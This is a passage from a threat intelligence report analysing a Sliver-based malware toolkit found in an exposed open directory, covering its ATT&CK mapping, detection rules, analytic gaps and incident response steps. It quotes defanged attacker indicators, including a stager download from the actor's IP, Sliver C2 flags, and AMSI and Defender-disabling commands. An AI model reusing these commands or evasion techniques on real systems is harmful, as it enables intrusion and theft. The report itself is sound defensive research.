| Command and Control  | T1071.001    | Web Protocols                                | HIGH           | Sliver --http mailuxe[.]net:443, --http mailmassange[.]duckdns[.]org:443, --http mailuxe[.]net:8443                                         |
| Command and Control  | T1573.002    | Asymmetric Cryptography                      | HIGH           | Sliver mTLS (mutual TLS) for C2 channel; confirmed by --http flag and Sliver default                                                |
| Command and Control  | T1105        | Ingress Tool Transfer                        | DEFINITE       | stager DownloadFile from hxxp[:]//45[.]94[.]31[.]220:8000/OneDriveSync[.]exe → %TEMP%\update.exe |


On persistence, T1547.001 (Registry Run Keys) was assessed and NOT observed. Behavioral sandbox analysis recorded zero registry writes by the sample, and memory forensics found no persistence keys. Persistence is operator-deployed after C2 establishment rather than loader-automated.

---

## 8. Detection Opportunities
{: .hl-tier-2}
{: .hl-tab-indicators}

Detection is organized by kill chain stage. Because the build pipeline can regenerate polymorphically distinct beacons in approximately 8 minutes, behavioral and structural detection anchors are prioritized over file-hash-based blocking.

**Full detection rules (YARA, Sigma, Suricata, EDR queries, SIEM queries) are in the separate detection file:**
`hunting-detections/sliver-open-directory-detections.md`

**Full machine-readable IOCs (33 indicators across file hashes, network, certificates, host, behavioral) are in:**
`ioc-feeds/sliver-open-directory-iocs.json`

### Detection by Kill Chain Stage

#### Stager Stage (stager.ps1)

**Highest-value behavioral detection. The stager has no evasion specific to telemetry:**

- **Three-event chain** (high fidelity): `powershell.exe` → outbound TCP to non-standard port 8000 → creating `update.exe` in `%TEMP%`. Three-event chain uniquely identifies stager activity. (Sysmon EID 3, EID 11)
- **Script Block Logging (EID 4104)** captures the full stager content: the string `amsiInitFailed` is a unique indicator and trivially detected in PowerShell logging.
- **Windows Defender EID 5001** fires if the stager successfully disables real-time protection (requires admin execution).
- Monitor for `Set-MpPreference -DisableRealtimeMonitoring` in PowerShell logging, a reliable behavioral indicator regardless of who calls it.

**Post-Execution Forensic Artifacts (if stager has already run):** For incident responders engaging after the stager has executed, the following artifacts are the primary evidence trail, particularly valuable when the beacon has been deleted or overwritten:

| Artifact | Location | Significance |
| --- | --- | --- |
| Dropped beacon | `%TEMP%\update.exe` | Primary recovery target, the beacon on disk; may already be deleted |
| PowerShell history | `%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` | May retain the stager invocation command; survives session end |
| Prefetch file | `C:\Windows\Prefetch\UPDATE.EXE-XXXXXXXX.pf` | Execution timestamp and run count; persists after beacon deletion; strong evidence of execution |
| Windows Defender event log | EID 5001 in Microsoft-Windows-Windows Defender/Operational | Confirms real-time protection was disabled (requires admin-level execution) |
| MRU entries | `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs` | Possible correlation to delivery document if user-lure delivery was used |

#### Loader Stage (OneDriveSync.exe / update.exe)

**Structural detection anchors that survive polymorphic rebuilds:**

- **Certificate serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6`**: every binary from this build pipeline carries this serial. Binary signed by `VMware, Inc. Code Signing` where issuer = subject (self-signed) is a high-fidelity anomaly; any code-signing cert with `CA:TRUE` is definitively scripted/fraudulent.
- **SysWhispers3 hash seed** `\x94\x8D\xEA\x9D` (little-endian `0x9DEA8D94`): compiled constant present in any binary using this SysWhispers3 configuration; YARA rule with this four-byte sequence and 600-entry sorted array structure identifies SysWhispers3 across polymorphic builds.
- **Hardcoded PEB spoofing string** `MicrosoftEdgeUpdate.exe --update-check --silent`: present in every build from this pipeline; detectable via process argument monitoring.
- **Path mismatch**: process claiming `MicrosoftEdgeUpdate.exe` identity running from `%TEMP%\update.exe` is a high-confidence indicator; EDR comparison of claimed vs. actual binary path.

**Behavioral API sequence fingerprint (EDR telemetry):** The sandbox-environment-check immediately preceding injection is a high-confidence, low-noise behavioral pattern detectable in EDR API call logs. The specific chain:

```
update.exe → GetSystemInfo()            (processor count check)
update.exe → GetTickCount()             (uptime check)
update.exe → NtOpenProcess()            (cross-process injection begins)
update.exe → NtAllocateVirtualMemory()  (shellcode staging)
update.exe → NtWriteVirtualMemory()     (shellcode write)
update.exe → NtProtectVirtualMemory()   (RX permission set)
update.exe → NtCreateThread()           (execution)
```

`GetSystemInfo → GetTickCount → cross-process NtOpenProcess` in immediate sequence is the behavioral fingerprint of a sandbox-checking injector. Critically: `GetSystemInfo` and `GetTickCount` are standard Win32 API calls that route through ntdll normally. They are **not** routed through the SysWhispers3 layer and remain visible to usermode EDR hooks even when the subsequent injection operations are not. This provides a behavioral detection anchor that survives SysWhispers3 evasion: the sandbox checks are observable even if the injection calls are not.

#### Runtime / Injection Stage

**Process hollowing and injection indicators:**

- **18-19 MB anonymous private memory region** (`PAGE_EXECUTE_READWRITE`, VadS tag) in any process: the Donut staging region size and protection are distinctive. Memory region scanner (malfind plugin) and EDR memory scanning detect this.
- **NOP sled followed by `0x9A` (CALLF)** at allocation base+0x59: Donut VEH bootstrap entry pattern; confirmed by memory forensics tool hexdump.
- `STATUS_CONFLICTING_ADDRESSES` (C0000018) in process LastStatus: injection precursor; observed across multiple debugger sessions.
- **Process Ghosting five-step chain**: `CreateFile` with `DELETE_ON_CLOSE` → `SetFileInformationByHandle(FileDispositionInfo)` → `NtCreateSection(SEC_IMAGE)` → `NtCreateProcessEx`, unusual and specific sequence detectable via kernel-level ETW callbacks.
- **Process with no resolvable on-disk image path**: Process Ghosting artifact; detectable via Process Explorer, EDR, or memory forensics tool.
- **ETW silence anomaly**: `sihost.exe` post-injection producing zero ETW events despite active network behavior is a high-confidence signal. A process that is active but produces no telemetry is itself the detection.

#### C2 Communication Stage

**Network-based detection (C2 domains and server fingerprinting):**

- Block and monitor `mailuxe[.]net`, `mailmassange[.]duckdns[.]org`, and `45[.]94[.]31[.]220` at network egress.
- Monitor `sihost.exe` for any outbound network connections to non-Microsoft addresses, legitimate sihost.exe connections are well-profiled and predominantly inbound/local; any outbound connection to an external IP is anomalous.
- **Certificate serial TLS detection**: monitor for TLS connections where the server certificate carries serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6`. This is the most durable C2 detection anchor.
- Monitor for periodic DNS queries to `*.duckdns[.]org` from internal hosts at regular intervals.
- **JARM fingerprinting** for the Sliver teamserver: Microsoft MSTIC documented Sliver-specific JARM hashes; the C2 server may be fingerprint-able even if the implant is not.
- Sliver mTLS with randomized certificates presents less-signatured TLS traffic than Cobalt Strike's well-documented profiles, but Go binary runtime characteristics (static compilation, memory allocation patterns, HTTP header combinations) remain detectable hunting targets per Microsoft MSTIC research.
- **Consistent POST request size (proxy/firewall log hunting):** Sliver beacon callbacks exhibit near-identical POST request sizes on each check-in cycle. Proxy and firewall logs showing consistent POST byte sizes (reference traffic from this campaign: ~1842 bytes) from a background process to an external host at irregular but bounded intervals (matching the 90-510 second callback window) are a beaconing fingerprint detectable without TLS inspection. Consistent byte-count POST traffic from a system process (`sihost.exe`) to a non-Microsoft external IP or domain at variable-but-bounded intervals is a viable SIEM hunting rule in environments without SSL inspection capability.

---

## 9. Analytical Caveats and Gaps
{: .hl-tier-2}
{: .hl-tab-confidence}

### Critical Assumptions

A1 assumes `mailuxe[.]net` resolves to 45[.]94[.]31[.]220. If that is wrong, and `mailuxe[.]net` resolves to a separate, better-protected C2 server, then blocking `45[.]94[.]31[.]220` alone would not disrupt C2 communications. A passive DNS lookup is the resolution path.

A2 concerns the actual C2 IP inside the Donut instance. I cannot confirm the C2 IP embedded in the AES-encrypted Donut section without offline decryption. The recovered AES-128-CTR key (`19 72 1F E6 E3 B0 CF 0C 32 0B 93 E0 C2 BE 91 1A`) and nonce (`EA 2A 1C 5A 8D E1 33 7B DA 31 47 65 40 51 D0 89`) enable offline decryption of the memory dump at VAD region `0x1f7f8e00000` to `0x1f7fa074fff`. **This is the highest-priority analytical gap.**

**A3, Excel.exe shares the same payload core as OneDriveSync.exe:** Assessed as HIGH confidence (90%) based on identical ~33 MB file size and same build date; the hash itself was not recovered. A second, uncharacterized C2 channel remains possible if Excel.exe uses a different configuration.

A4 assumes the open directory exposure was accidental. The evidence is strong, with an unencrypted private key exposed, the build log left in the serving directory, and a sub-7-hour exposure window after the build. I put the probability of a deliberate decoy under 3 percent. If that is wrong, every artifact should be re-evaluated as potentially misleading.

**A5, stager.ps1 is the primary delivery mechanism:** If the stager is a test artifact, the primary delivery vector for victim compromise is unknown.

A6 assumes the hollow process target is sihost.exe. build.log explicitly names `C:\Windows\System32\sihost.exe`, but it is not live-confirmed, because the ScareCrow config could override the build.log specification.

A7 assumes the threat actor is a cybercrime operator. If a state actor is deliberately using commodity tools as cover, a false flag, the threat model should be substantially elevated. I put that probability under 5 percent.

### Analytical Gaps Summary


| Gap                                          | Impact                                                                               | Priority |
| -------------------------------------------- | ------------------------------------------------------------------------------------ | -------- |
| Actual C2 IP in Donut instance not confirmed | Cannot confirm beacon callout destination; blocking 45[.]94[.]31[.]220 may be insufficient | CRITICAL |
| Excel.exe hash not recovered                 | Potential parallel campaign with uncharacterized C2                                  | HIGH     |
| mailuxe[.]net passive DNS history              | Cannot confirm registration date or resolve H1/H2 hypothesis                         | HIGH     |
| Hollow target not live-confirmed             | Monitoring focused on sihost.exe based on assumption                                 | MEDIUM   |
| Sliver PE not extracted from memory          | Cannot confirm Sliver version or additional config options                           | MEDIUM   |
| AMSI patch bytes not byte-verified           | Cannot confirm AmsiScanBuffer was actually patched                                   | LOW      |
| Canary domain behavior not tested            | Whether the beacon aborts in an analysis environment is uncertain                           | LOW      |
| Build workspace on internal endpoint not assessed | Implicitly a different threat scenario, see note below                         | LOW      |


**Build workspace discovery on internal endpoints:** I cover the open directory exposure scenario here. The build workspace was accessible via a public-facing port. If `build.log`, the UUID-named workspace directory (`/var/tmp/.cache-1f6a38a2-1771081283/`), or the presence of ScareCrow, Donut, or SysWhispers3 binaries is discovered during EDR triage of an **internal endpoint** rather than via external scanning, the implications differ significantly. Discovery on an internal host indicates deep host access, an internal staging environment, or a potential insider threat, not an accidental exposure of a public-facing server. For endpoint forensics triage, the workspace UUID `1f6a38a2-1771081283` is a specific hunt string for EDR process telemetry and filesystem logs. Presence of Go 1.24.2 toolchain installation outside expected developer environments on the same host strengthens the assessment.

---

## 10. Response Guidance
{: .hl-tier-2}
{: .hl-tab-indicators}

### If This Infrastructure or Toolkit is Observed

**Priority 1: Immediate Containment**

- Isolate any system that executed `stager.ps1` or made outbound connections to `45[.]94[.]31[.]220`, `mailuxe[.]net`, or `mailmassange[.]duckdns[.]org`
- Block all three C2 destinations at network egress: `45[.]94[.]31[.]220`, `mailuxe[.]net` (ports 443, 8443), `mailmassange[.]duckdns[.]org` (port 443); also block AS210558 prefix space per threat intelligence guidance
- Preserve forensic state before remediation: Memory forensics tool memory capture of affected systems enables Donut instance decryption and Sliver configuration recovery
- Rotate credentials for any accounts that authenticated on potentially affected systems

**Priority 2: Investigation**

- Deploy the detection signatures from `hunting-detections/sliver-open-directory-detections.md` across endpoint detection platforms
- Hunt for the certificate serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6` in TLS connection logs and signed file records
- Examine `sihost.exe` on potentially affected systems for injected threads not originating from its own image
- Review PowerShell Script Block Logging (EID 4104) for `amsiInitFailed` string and `Set-MpPreference -DisableRealtimeMonitoring` calls
- Check for processes with no resolvable on-disk image path (Process Ghosting artifact)

**Priority 3: Scope Assessment**

- Determine whether `Excel.exe` was also used as a delivery mechanism: the parallel delivery track is uncharacterized
- Assess whether any endpoints made DNS queries to `mailmassange[.]duckdns[.]org` or `mailuxe[.]net` in the period from 2026-02-14 onward
- Evaluate whether the private signing key (`key.pem`) was downloaded by parties other than analysts, third-party VMware-impersonating binaries with the same certificate serial may emerge

**Priority 4: Remediation Approach**

Remediation strategy should reflect the injection architecture:

- Systems where Sliver successfully established C2 and an operator took interactive actions: full rebuild is recommended due to unknown scope of operator-deployed persistence mechanisms
- Systems where the stager ran but injection failed (C2 offline): targeted remediation may be viable, remove identified beacon artifacts from temporary directories, validate no persistence keys were written, monitor for resumed activity
- The loader itself installs no persistence (DEFINITE, confirmed by behavioral sandbox and memory forensics tool); persistence scope depends entirely on operator actions taken via C2 after successful beacon establishment

### Proactive Threat Hunting (No Confirmed Infection)

- Deploy YARA rule targeting SysWhispers3 hash seed `\x94\x8D\xEA\x9D` across endpoint memory scanning
- Hunt for TLS connections with certificate serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6`
- Search historical network logs for connections to `45[.]94[.]31[.]220:8000`, `mailuxe[.]net`, `mailmassange[.]duckdns[.]org`
- Monitor for processes claiming `MicrosoftEdgeUpdate.exe` identity running from non-standard paths
- Review PowerShell EID 4104 logs for `amsiInitFailed` and `DownloadFile` from `45[.]94[.]31[.]220`
- Enable kernel-level ETW telemetry providers (such as Microsoft-Windows-Threat-Intelligence) for enhanced visibility into syscall execution origins. This is the most effective counter to SysWhispers3-based evasion

---

## 11. Confidence Summary
{: .hl-tier-2}
{: .hl-tab-confidence}

This report already carries confidence labels through Sections 3, 6, 7, and 9. I collect them here by level rather than leave a reader to gather them section by section.

**DEFINITE**: the active injection mode is process hollowing, confirmed by the XZ config header mode byte and by dynamic analysis. Of the 26 techniques in the Section 7 ATT&CK mapping, 18 carry this label, including the code-signing certificate infrastructure, the PowerShell stager, native syscalls via SysWhispers3, parent-PID spoofing, masquerading as a signed VMware binary, software packing and stripped symbols, the AES-encrypted Donut instance, the anti-VM and anti-sandbox checks, and the ingress tool transfer from the build server.

**HIGH**: Attacker control of `mailuxe[.]net`, based on its explicit reference in the recovered build log. That `Excel.exe` shares the same payload core as `OneDriveSync.exe`, which I hold at 90 percent, based on an identical roughly 33 MB file size and matching build date, though the hash itself was not recovered. Three of the Section 7 ATT&CK rows carry this label: PEB command-line masquerading, and the two C2 techniques, web protocols and mutual TLS.

**MODERATE**: the threat category, cybercrime, most likely an access broker or post-access monetization operation, which I hold at 75 percent. The `sihost.exe` process-hollowing target, which I hold at 75 percent from the build log alone, not confirmed in live analysis. The Sliver teamserver listener location, which I hold at 70 percent, since the actual C2 may sit on separate infrastructure if `mailuxe[.]net` resolves elsewhere. My judgment that this is a single, distinct threat actor rather than multiple operators sharing the same toolchain, which I hold at 70 percent. Five of the Section 7 ATT&CK rows carry this label, covering user execution of the lure file, process ghosting, module stomping, indicator removal via delayed file deletion, and process discovery ahead of PID spoofing.

**LOW**: the competing hypothesis that this is a state-sponsored operator using commodity tools as cover, which I hold at 5 percent against the 75 percent I give the cybercrime hypothesis and the 20 percent I give a skilled individual criminal.

**INSUFFICIENT**: named attribution to a known threat group. Research found no infrastructure overlap with any previously reported campaign, `mailuxe[.]net` carries no prior malicious history, the hosting provider serves thousands of unrelated domains, and the build-pipeline fingerprint (ScareCrow, Donut, SysWhispers3) is consistent with multiple independent operators using the same public tools. That is why I designate the operator **<a href="/actors/UTA-2026-001/">UTA-2026-001</a>** rather than name an actor.

---

## Appendix A: IOC and Detection File References {#appendix-a}
{: .hl-tier-2}
{: .hl-tab-indicators}

### IOC Feed (Machine-Readable)

The IOC feed is at [`sliver-open-directory-iocs.json`]({{ "/ioc-feeds/sliver-open-directory-iocs.json" | relative_url }}).

It carries 33 indicators across these categories:

- File hashes: 6 (2 MD5, 2 SHA1, 2 SHA256, for OneDriveSync.exe and compressed.exe)
- Network indicators: 5 (1 IPv4, 2 domains, 2 URLs)
- Certificate indicators: 1 (serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6`)
- File path indicators: 3
- Memory indicators: 2 (Donut region pattern, AES key/nonce)
- String IOCs: 8
- Behavioral indicators: 8
- TLP: WHITE, suitable for sharing without restrictions
- Note: IOCs include confidence levels and false-positive risk ratings; the certificate serial and behavioral indicators are rated highest for durability across polymorphic rebuilds.

### Detection Rules

The detection file is at [`sliver-open-directory-detections`]({{ "/hunting-detections/sliver-open-directory-detections/" | relative_url }}).

It covers YARA (file and memory), Sigma (behavioral), Suricata (network), EDR queries across multiple platforms, and SIEM queries for Splunk and Elastic.
The rules target architectural constants that survive polymorphic regeneration, the SysWhispers3 hash seed, the Donut VEH bootstrap pattern, the XZ config header mode byte structure, and the fraudulent certificate serial, alongside specific-hash rules for the confirmed samples.

**License:** CC BY 4.0

---

## Appendix B: Research References {#appendix-b}
{: .hl-tier-2}
{: .hl-tab-confidence}

### Tier 1 Sources (Authoritative)

- MITRE ATT&CK T1055.012 (Process Hollowing): [https://attack.mitre.org/techniques/T1055/012/](https://attack.mitre.org/techniques/T1055/012/)
- MITRE ATT&CK T1134.004 (PPID Spoofing): [https://attack.mitre.org/techniques/T1134/004/](https://attack.mitre.org/techniques/T1134/004/)
- MITRE ATT&CK T1685 (ETW patching): [https://attack.mitre.org/techniques/T1685/](https://attack.mitre.org/techniques/T1685/)
- MITRE ATT&CK T1553.002 (Code Signing): [https://attack.mitre.org/techniques/T1553/002/](https://attack.mitre.org/techniques/T1553/002/)
- GitHub optiv/ScareCrow: [https://github.com/optiv/ScareCrow](https://github.com/optiv/ScareCrow)
- GitHub klezVirus/SysWhispers3: [https://github.com/klezVirus/SysWhispers3](https://github.com/klezVirus/SysWhispers3)
- GitHub TheWover/donut: [https://github.com/TheWover/donut](https://github.com/TheWover/donut)
- IPinfo.io AS210558 record: [https://ipinfo.io/AS210558](https://ipinfo.io/AS210558)
- PeeringDB AS210558: [https://www.peeringdb.com/net/34338](https://www.peeringdb.com/net/34338)

### Tier 2 Sources (Reputable)

- Microsoft MSTIC "Looking for the Sliver Lining" (Aug 2022): [https://www.microsoft.com/en-us/security/blog/2022/08/24/looking-for-the-sliver-lining-hunting-for-emerging-command-and-control-frameworks/](https://www.microsoft.com/en-us/security/blog/2022/08/24/looking-for-the-sliver-lining-hunting-for-emerging-command-and-control-frameworks/)
- Proofpoint "TA551 Uses SLIVER Red Team Tool in New Activity": [https://www.proofpoint.com/us/blog/security-briefs/ta551-uses-sliver-red-team-tool-new-activity](https://www.proofpoint.com/us/blog/security-briefs/ta551-uses-sliver-red-team-tool-new-activity)
- Cybereason "Sliver C2 Leveraged by Many Threat Actors": [https://www.cybereason.com/blog/sliver-c2-leveraged-by-many-threat-actors](https://www.cybereason.com/blog/sliver-c2-leveraged-by-many-threat-actors)
- Synacktiv "KrustyLoader: Rust malware linked to Ivanti ConnectSecure compromises" (Jan 2024), [https://www.synacktiv.com/en/publications/krustyloader-rust-malware-linked-to-ivanti-connectsecure-compromises](https://www.synacktiv.com/en/publications/krustyloader-rust-malware-linked-to-ivanti-connectsecure-compromises)
- VMRay "Advantage Attacker: EDR Bypass Tools, ScareCrow", [https://www.vmray.com/advantage-attacker-edr-bypass-tools-scarecrow/](https://www.vmray.com/advantage-attacker-edr-bypass-tools-scarecrow/)
- Elastic Security Labs "Doubling Down: Detecting In-Memory Threats with Kernel ETW Call Stacks", [https://www.elastic.co/security-labs/doubling-down-etw-callstacks](https://www.elastic.co/security-labs/doubling-down-etw-callstacks)
- Elastic Security Labs "Call Stacks: No More Free Passes For Malware", [https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- Elastic Security Labs / Gabriel Landau Process Ghosting research (2021)
- IBM X-Force "Reflective call stack detections and evasions": [https://www.ibm.com/think/x-force/reflective-call-stack-detections-evasions](https://www.ibm.com/think/x-force/reflective-call-stack-detections-evasions)
- ReversingLabs "You are you, but so am I, certificate impersonation", [https://www.reversinglabs.com/blog/digital-certificatesyou-are-you-but-so-am-i](https://www.reversinglabs.com/blog/digital-certificatesyou-are-you-but-so-am-i)
- Red Canary "Certified evil: Investigating signed malicious binaries", [https://redcanary.com/blog/threat-detection/code-signing-certificates/](https://redcanary.com/blog/threat-detection/code-signing-certificates/)
- Recorded Future 2024 Malicious Infrastructure Report: [https://www.recordedfuture.com/research/2024-malicious-infrastructure-report](https://www.recordedfuture.com/research/2024-malicious-infrastructure-report)
- Optiv "ScareCrow Payload Creation Framework": [https://www.optiv.com/insights/source-zero/tools/scarecrow](https://www.optiv.com/insights/source-zero/tools/scarecrow)

### Tier 3 Sources (Community: Corroborated)

- Krebs on Security "Who's Behind the Seized Forums 'Cracked' & 'Nulled'?" (Feb 2025), [https://krebsonsecurity.com/2025/02/whos-behind-the-seized-forums-cracked-nulled/](https://krebsonsecurity.com/2025/02/whos-behind-the-seized-forums-cracked-nulled/)
- [Hunt.io](https://hunt.io/) "Pentester or Threat Actor?": [https://hunt.io/blog/pentester-or-threat-actor-open-directory-exposes-test-results-and-possible-targeting-of-government-organizations](https://hunt.io/blog/pentester-or-threat-actor-open-directory-exposes-test-results-and-possible-targeting-of-government-organizations)
- [Hunt.io](https://hunt.io/) "Open Directories Expose Publicly Available Tools Targeting Asian Organizations", [https://hunt.io/blog/open-directories-expose-publicly-available-tools-targeting-asian-organizations](https://hunt.io/blog/open-directories-expose-publicly-available-tools-targeting-asian-organizations)

---

## License
{: .hl-tier-2}
{: .hl-tab-confidence}

© 2026 Joseph, The Hunters Ledger. Licensed under [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/), free to republish and adapt, including commercially, with attribution to The Hunters Ledger and a link to the original.
